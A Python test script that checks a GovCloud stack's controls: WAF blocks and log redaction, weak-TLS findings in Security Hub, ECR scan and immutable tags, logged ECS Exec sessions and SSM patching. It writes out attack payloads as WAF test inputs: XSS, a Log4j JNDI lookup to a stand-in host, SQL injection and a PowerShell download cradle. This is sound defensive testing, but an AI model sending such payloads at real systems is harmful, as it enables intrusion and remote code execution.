"""Probe the GovCloud data-plane proof stack and write the results as JSON.

Usage:
    terraform output -json probe > probe-inputs.json
    python probe.py probe-inputs.json [dev-profile] > govcloud-member-dataplane-run.json

The profile defaults to govcloud-dev-admin (or PROBE_DEV_PROFILE). Every AWS
client uses FIPS endpoints. Needs the AWS CLI and its session-manager-plugin
for the ECS Exec check. Takes 15 to 40 minutes: load balancer logs arrive every
5 minutes and the maintenance window opens every 15.

Behavior only; member-baseline reads the configuration back:
  waf-hardened           attack requests through the load balancer, each block
                         attributed to its rule in the WAF log; a flood last
  weak-tls-traffic-detector  handshakes on an ALB and an NLB, graded from their logs
  incident-notifications a live HIGH Security Hub finding from that detector
                         reaches the incident topic's subscriber
  ecr-hardened           an older Amazon Linux image is pushed through the ECR
                         API (no Docker needed) and scanned; its tag stays put
  ecs-fargate-hardened   a task runs that image; an ECS Exec session is logged
  ssm-patching-hardened  the maintenance window patches a node months behind
One failed check never stops the others. The account ID in the output is
replaced with a placeholder.
"""

import hashlib
import json
import os
import pathlib
import subprocess
import sys
import time
import urllib.parse
import urllib.request

os.environ["AWS_USE_FIPS_ENDPOINT"] = "true"  # before any client is built

import boto3  # noqa: E402
from botocore.config import Config  # noqa: E402
from botocore.exceptions import ClientError  # noqa: E402

if len(sys.argv) < 2:
    sys.exit(__doc__)
cfg = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8-sig"))
profile = sys.argv[2] if len(sys.argv) > 2 else os.environ.get("PROBE_DEV_PROFILE", "govcloud-dev-admin")
region, account = cfg["region"], cfg["dev_account_id"]
session = boto3.Session(profile_name=profile, region_name=region)
# The flood holds one Lambda call open for up to 150 seconds.
slow = Config(read_timeout=200, retries={"max_attempts": 0})
started_ms = int(time.time() * 1000)
started_iso = time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(started_ms / 1000))
results, setup, state = [], {}, {}

PUBLIC_REPO = "amazonlinux/amazonlinux"
PUBLIC_TAG = "2023.9.20251110.1"  # over a year old, so the scan has something to find


def client(name, **kw):
    return session.client(name, **kw)


def check(module, name, fn):
    """fn returns (passed, observed). An exception is a failed check."""
    try:
        passed, observed = fn()
    except Exception as exc:  # noqa: BLE001 - the error text is the evidence
        passed, observed = False, f"{type(exc).__name__}: {exc}"
    results.append({"module": module, "check": name, "passed": bool(passed), "observed": observed})
    print(f"{'ok  ' if passed else 'FAIL'} {module}: {name}", file=sys.stderr, flush=True)


def attempt(fn):
    """Run a setup step; return its error text instead of raising."""
    try:
        return fn()
    except Exception as exc:  # noqa: BLE001
        return f"{type(exc).__name__}: {exc}"


def wait_for(fn, minutes, every=15):
    """Poll fn until it returns something truthy; return its last value."""
    deadline = time.time() + minutes * 60
    while True:
        value = fn()
        if value or time.time() > deadline:
            return value
        time.sleep(every)


def invoke(name, payload):
    response = client("lambda", config=slow).invoke(FunctionName=name, Payload=json.dumps(payload).encode())
    body = json.loads(response["Payload"].read())
    if response.get("FunctionError"):
        raise RuntimeError(json.dumps(body)[:500])
    return body


# --- Traffic: TLS handshakes, then WAF requests (the flood comes last) ----------

setup["tls"] = attempt(lambda: invoke(cfg["client_function"], {"action": "tls"}))

# name: (query string, headers, rule that should stop it; None = let through)
REQUESTS = {
    "plain": ("", {"Authorization": "ftlgov-placeholder-value", "Cookie": "id=ftlgov-placeholder-value"}, None),
    "xss": ("q=<script>alert(1)</script>", {}, "AWSManagedRulesCommonRuleSet"),
    "log4j": ("", {"X-Probe": "${jndi:ldap://example.invalid/a}"}, "AWSManagedRulesKnownBadInputsRuleSet"),
    "sqli": ("id=1' UNION SELECT username, password FROM users--", {}, "AWSManagedRulesSQLiRuleSet"),
    "powershell": ("run=powershell.exe -NoProfile Invoke-Expression (New-Object Net.WebClient).DownloadString('x')", {}, "AWSManagedRulesWindowsRuleSet"),
}
statuses = attempt(lambda: invoke(cfg["client_function"], {"action": "waf", "requests": [
    {"name": name, "path": f"/probe-{name}?{urllib.parse.quote(query, safe='=')}", "headers": headers}
    for name, (query, headers, _) in REQUESTS.items()
]}))
setup["waf_statuses"] = statuses
# Only once nothing else needs an answer from the load balancer.
flood = attempt(lambda: invoke(cfg["client_function"], {"action": "flood"}))


def waf_records(uri):
    logs = client("logs").get_paginator("filter_log_events")
    return [
        json.loads(e["message"])
        for page in logs.paginate(logGroupName=cfg["waf_log_group"], startTime=started_ms, filterPattern=f'{{ $.httpRequest.uri = "{uri}" }}')
        for e in page["events"]
    ]


def waf_verdict(name):
    def fn():
        want = REQUESTS[name][2]
        records = wait_for(lambda: waf_records(f"/probe-{name}"), 5)
        if not records:
            return False, {"status": statuses, "log": "no record within 5 minutes"}
        seen = {"status": statuses[name], "action": records[-1]["action"], "terminating_rule": records[-1]["terminatingRuleId"]}
        if want is None:
            return seen["status"] == 200 and seen["action"] == "ALLOW", seen
        return seen["status"] == 403 and seen["action"] == "BLOCK" and seen["terminating_rule"] == want, seen
    return fn


def waf_redaction():
    record = waf_records("/probe-plain")[-1]
    seen = {h["name"].lower(): h["value"] for h in record["httpRequest"]["headers"] if h["name"].lower() in ("authorization", "cookie")}
    return len(seen) == 2 and "ftlgov-placeholder-value" not in json.dumps(record), seen


def waf_rate():
    blocked = wait_for(lambda: [r for r in waf_records("/flood") if r["action"] == "BLOCK"], 5)
    rules = sorted({r["terminatingRuleId"] for r in blocked})
    return "403" in flood["codes"] and rules == ["RateLimitPerIp"], {**flood, "blocked_by": rules}


check("waf-hardened", "An ordinary request passes the web ACL and reaches the load balancer", waf_verdict("plain"))
check("waf-hardened", "Cross-site scripting is blocked by the common rule set", waf_verdict("xss"))
check("waf-hardened", "A Log4j lookup header is blocked by the known-bad-inputs rule set", waf_verdict("log4j"))
check("waf-hardened", "SQL injection is blocked by the SQLi rule set", waf_verdict("sqli"))
check("waf-hardened", "PowerShell injection is blocked by the Windows rule set", waf_verdict("powershell"))
check("waf-hardened", "Authorization and Cookie values are redacted in the delivered log", waf_redaction)
check("waf-hardened", "A flood from one address is blocked by the rate rule", waf_rate)

# --- ecr-hardened: push, scan, immutable tag --------------------------------------

MANIFEST_TYPES = ", ".join([
    "application/vnd.oci.image.index.v1+json", "application/vnd.docker.distribution.manifest.list.v2+json",
    "application/vnd.oci.image.manifest.v1+json", "application/vnd.docker.distribution.manifest.v2+json",
])


def public_get(path, pull_auth):
    request = urllib.request.Request(
        f"https://public.ecr.aws/v2/{PUBLIC_REPO}/{path}",
        headers={"Authorization": f"Bearer {pull_auth}", "Accept": MANIFEST_TYPES},
    )
    with urllib.request.urlopen(request, timeout=120) as response:
        return response.read()


def public_blob(digest, pull_auth):
    data = public_get(f"blobs/{digest}", pull_auth)
    if f"sha256:{hashlib.sha256(data).hexdigest()}" != digest:
        raise RuntimeError(f"digest mismatch for {digest}")
    return data


def push_image():
    ecr, repo = client("ecr"), cfg["ecr_repository"]
    url = f"https://public.ecr.aws/token/?service=public.ecr.aws&scope=repository:{PUBLIC_REPO}:pull"
    with urllib.request.urlopen(url, timeout=30) as response:
        pull_auth = json.load(response)["token"]
    index = json.loads(public_get(f"manifests/{PUBLIC_TAG}", pull_auth))
    digest = next(m["digest"] for m in index["manifests"] if m["platform"]["architecture"] == "amd64")
    raw = public_get(f"manifests/{digest}", pull_auth)
    if f"sha256:{hashlib.sha256(raw).hexdigest()}" != digest:
        raise RuntimeError("manifest digest mismatch")
    manifest = json.loads(raw)
    for blob in [manifest["config"], *manifest["layers"]]:
        there = ecr.batch_check_layer_availability(repositoryName=repo, layerDigests=[blob["digest"]])["layers"]
        if there and there[0]["layerAvailability"] == "AVAILABLE":
            continue
        data = public_blob(blob["digest"], pull_auth)
        upload = ecr.initiate_layer_upload(repositoryName=repo)
        part = upload["partSize"]
        for start in range(0, len(data), part):
            piece = data[start:start + part]
            ecr.upload_layer_part(repositoryName=repo, uploadId=upload["uploadId"], partFirstByte=start,
                                  partLastByte=start + len(piece) - 1, layerPartBlob=piece)
        ecr.complete_layer_upload(repositoryName=repo, uploadId=upload["uploadId"], layerDigests=[blob["digest"]])
    state["manifest"] = (raw.decode(), manifest["mediaType"])
    try:
        ecr.put_image(repositoryName=repo, imageManifest=raw.decode(), imageManifestMediaType=manifest["mediaType"], imageTag="v1")
    except ecr.exceptions.ImageAlreadyExistsException:
        pass  # a rerun
    return {"source": f"public.ecr.aws/{PUBLIC_REPO}:{PUBLIC_TAG}", "digest": digest}


setup["push_image"] = attempt(push_image)


def ecr_scan():
    def finished():
        try:
            found = client("ecr").describe_image_scan_findings(repositoryName=cfg["ecr_repository"], imageId={"imageTag": "v1"})
        except ClientError as exc:
            if exc.response["Error"]["Code"] == "ScanNotFoundException":
                return None
            raise
        return found if found["imageScanStatus"]["status"] in ("COMPLETE", "FAILED") else None
    found = wait_for(finished, 10)
    if not found:
        return False, "no finished scan within 10 minutes"
    counts = found.get("imageScanFindings", {}).get("findingSeverityCounts", {})
    seen = {"status": found["imageScanStatus"]["status"], "severity_counts": counts}
    return seen["status"] == "COMPLETE" and sum(counts.values()) > 0, seen


def ecr_immutable():
    manifest, media_type = state["manifest"]
    # Same content, different bytes, so a different digest under the same tag.
    changed = json.dumps(json.loads(manifest), indent=1)
    try:
        client("ecr").put_image(repositoryName=cfg["ecr_repository"], imageManifest=changed, imageManifestMediaType=media_type, imageTag="v1")
        return False, "the tag was overwritten"
    except ClientError as exc:
        code = exc.response["Error"]["Code"]
        return code == "ImageTagAlreadyExistsException", {"code": code}


check("ecr-hardened", "An image pushed to the repository is scanned on push and its findings are reported", ecr_scan)
check("ecr-hardened", "Pushing a different image to an existing tag is refused", ecr_immutable)

# --- ecs-fargate-hardened: a task and a logged ECS Exec session --------------------

MARKER = f"ftlgov-exec-{started_ms}"


def run_task():
    out = client("ecs").run_task(
        cluster=cfg["ecs_cluster"], taskDefinition=cfg["task_definition"], launchType="FARGATE", enableExecuteCommand=True,
        networkConfiguration={"awsvpcConfiguration": {
            "subnets": [cfg["task_subnet_id"]], "securityGroups": [cfg["task_security_group"]], "assignPublicIp": "DISABLED"}},
    )
    if out["failures"]:
        raise RuntimeError(out["failures"])
    state["task"] = out["tasks"][0]["taskArn"]
    return "started"


setup["run_task"] = attempt(run_task)


def task_state():
    return client("ecs").describe_tasks(cluster=cfg["ecs_cluster"], tasks=[state["task"]])["tasks"][0]


def log_lines(prefix):
    logs = client("logs").get_paginator("filter_log_events")
    pages = logs.paginate(logGroupName=cfg["ecs_log_group"], logStreamNamePrefix=prefix, startTime=started_ms)
    return [e["message"] for page in pages for e in page["events"]]


def task_runs():
    task_id = state["task"].rsplit("/", 1)[-1]

    def settled():
        t = task_state()
        return t if t["lastStatus"] == "STOPPED" or any("PROOF-READY" in line for line in log_lines(f"proof/proof/{task_id}")) else None
    t = wait_for(settled, 10) or task_state()
    lines = log_lines(f"proof/proof/{task_id}")
    seen = {"status": t["lastStatus"], "stopped_reason": t.get("stoppedReason"), "log_lines": lines[:5]}
    return t["lastStatus"] == "RUNNING" and any("PROOF-READY" in line for line in lines), seen


def exec_logged():
    def agent_up():
        agents = task_state()["containers"][0].get("managedAgents", [])
        return any(a["name"] == "ExecuteCommandAgent" and a["lastStatus"] == "RUNNING" for a in agents)
    if not wait_for(agent_up, 5):
        return False, "the ECS Exec agent did not start"
    run = subprocess.run(
        ["aws", "ecs", "execute-command", "--cluster", cfg["ecs_cluster"], "--task", state["task"], "--container", "proof",
         "--interactive", "--command", f"echo {MARKER}", "--profile", profile, "--region", region],
        stdin=subprocess.DEVNULL, capture_output=True, text=True, timeout=120, check=False,
    )
    found = wait_for(lambda: [line for line in log_lines("ecs-execute-command") if MARKER in line], 5)
    seen = {"exit_code": run.returncode, "session_output_in_log_group": bool(found)}
    if not found:
        seen["cli_tail"] = (run.stdout + run.stderr)[-400:]
    return found, seen


check("ecs-fargate-hardened", "A Fargate task runs the scanned image and writes to the encrypted log group", task_runs)
check("ecs-fargate-hardened", "An ECS Exec session is recorded in the encrypted log group", exec_logged)
if "task" in state:
    setup["stop_task"] = attempt(lambda: client("ecs").stop_task(cluster=cfg["ecs_cluster"], task=state["task"], reason="probe finished") and "stopped")

# --- weak-tls-traffic-detector and incident-notifications ----------------------------


def elb_logs():
    pages = client("s3").get_paginator("list_objects_v2").paginate(Bucket=f"ftlgov-dp-elb-logs-{account}")
    names = [o["Key"].rsplit("/", 1)[-1] for page in pages for o in page.get("Contents", [])]
    kinds = {"alb": sum(n.startswith("conn_log_") for n in names), "nlb": sum("_net." in n for n in names)}
    return kinds if all(kinds.values()) else None


def detector_runs():
    if not wait_for(elb_logs, 15, every=30):
        return False, "no ALB connection log and NLB access log within 15 minutes"
    time.sleep(60)  # the flood's log files can land just after the first ones
    detail = json.loads(invoke(cfg["tls_lambda"], {})["body"])
    state["detector"] = detail
    return detail["elb_objects_read"] >= 2 and detail["elb_lines_unparsed"] == 0, detail


def elb_findings(kind, lb):
    def fn():
        def imported():
            return client("securityhub").get_findings(Filters={
                "GeneratorId": [{"Value": "weak-tls-traffic-detector", "Comparison": "EQUALS"}],
                "Title": [{"Value": f"FAIL: weak or legacy TLS negotiated ({kind})", "Comparison": "EQUALS"}],
            }, MaxResults=100)["Findings"]
        found = wait_for(imported, 3)
        mine = [f for f in found if f["Resources"][0]["Id"].endswith(f"loadbalancer/{lb}")]
        seen = [{"severity": f["Severity"]["Label"], **{k: f["ProductFields"].get(k) for k in ("tlsVersion", "cipherSuite", "keyExchange")}} for f in mine]
        return any(s["severity"] == "HIGH" for s in seen), seen or "no finding for this load balancer"
    return fn


def live_finding_delivered():
    sqs, url = client("sqs"), cfg["incident_queue_url"]

    def received():
        for message in sqs.receive_message(QueueUrl=url, MaxNumberOfMessages=10, WaitTimeSeconds=10).get("Messages", []):
            text = json.loads(message["Body"]).get("Message", "")
            sqs.delete_message(QueueUrl=url, ReceiptHandle=message["ReceiptHandle"])
            if '"weak-tls-traffic-detector"' not in text:
                continue
            event = json.loads(text)
            finding = event["detail"]["findings"][0]
            # HIGH, and updated during this run: the queue can hold an earlier run's messages.
            if finding["Severity"]["Label"] == "HIGH" and finding["UpdatedAt"][:19] >= started_iso:
                return event
        return None
    event = wait_for(received, 5, every=1)
    if not event:
        return False, "no Security Hub finding delivered within 5 minutes"
    finding = event["detail"]["findings"][0]
    return True, {"source": event["source"], "detail_type": event["detail-type"], "title": finding["Title"], "severity": finding["Severity"]["Label"]}


check("weak-tls-traffic-detector", "Reads real ALB connection logs and NLB access logs, with every line parsed", detector_runs)
check("weak-tls-traffic-detector", "The ALB handshake on P-256 is imported into Security Hub as HIGH", elb_findings("alb-connection-log", cfg["alb_id"]))
check("weak-tls-traffic-detector", "The NLB handshake on P-256 is imported into Security Hub as HIGH", elb_findings("nlb-access-log", cfg["nlb_id"]))
check("incident-notifications", "A live HIGH Security Hub finding reaches the incident topic's subscriber", live_finding_delivered)

# --- ssm-patching-hardened ------------------------------------------------------------


def patch_output_keys():
    pages = client("s3").get_paginator("list_objects_v2").paginate(Bucket=cfg["patch_logs_bucket"], Prefix="patch-outputs/")
    return [o["Key"] for page in pages for o in page.get("Contents", []) if cfg["node_id"] in o["Key"]]


def node_patched():
    ssm, node = client("ssm"), cfg["node_id"]

    def installed():
        states = ssm.describe_instance_patch_states(InstanceIds=[node])["InstancePatchStates"]
        return states[0] if states and states[0]["Operation"] == "Install" else None
    done = wait_for(installed, 35, every=30)
    if not done:
        info = ssm.describe_instance_information(Filters=[{"Key": "InstanceIds", "Values": [node]}])["InstanceInformationList"]
        return False, {"patched": "no Install run within 35 minutes", "ssm_ping": info[0]["PingStatus"] if info else "not registered"}
    launched = client("ec2").describe_instances(InstanceIds=[node])["Reservations"][0]["Instances"][0]["LaunchTime"]
    pages = ssm.get_paginator("describe_instance_patches").paginate(InstanceId=node, Filters=[{"Key": "State", "Values": ["Installed"]}])
    new = [p["Title"] for page in pages for p in page["Patches"] if p["InstalledTime"] > launched]
    baseline = ssm.get_patch_baseline_for_patch_group(PatchGroup="FedRAMPCompliance", OperatingSystem="AMAZON_LINUX_2023")["BaselineId"]
    seen = {"patches_installed_since_launch": len(new), "examples": new[:3], "failed": done["FailedCount"], "missing": done["MissingCount"],
            "module_baseline_used": done["BaselineId"] == baseline,
            # The maintenance window's task writes there; a manual run would not by default.
            "window_task_output": bool(wait_for(patch_output_keys, 5))}
    return new and not done["FailedCount"] and seen["module_baseline_used"] and seen["window_task_output"], seen


def patch_output():
    keys = wait_for(patch_output_keys, 5)
    if not keys:
        return False, "no output from the node within 5 minutes"
    head = client("s3").head_object(Bucket=cfg["patch_logs_bucket"], Key=keys[0])
    seen = {"objects": len(keys), "example": keys[0].rsplit("/", 1)[-1], "encryption": head.get("ServerSideEncryption")}
    return seen["encryption"] == "aws:kms", seen


check("ssm-patching-hardened", "The maintenance window installs approved patches on a node that was months behind", node_patched)
check("ssm-patching-hardened", "The node's patch output is in the KMS-encrypted patch-log bucket", patch_output)

# --- output -----------------------------------------------------------------------------

report = {
    "run_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    "partition": "aws-us-gov",
    "region": region,
    "passed": sum(r["passed"] for r in results),
    "total": len(results),
    "setup": setup,
    "results": results,
}
print(json.dumps(report, indent=2, default=str).replace(account, "333333333333"))
sys.exit(0 if report["passed"] == report["total"] else 1)
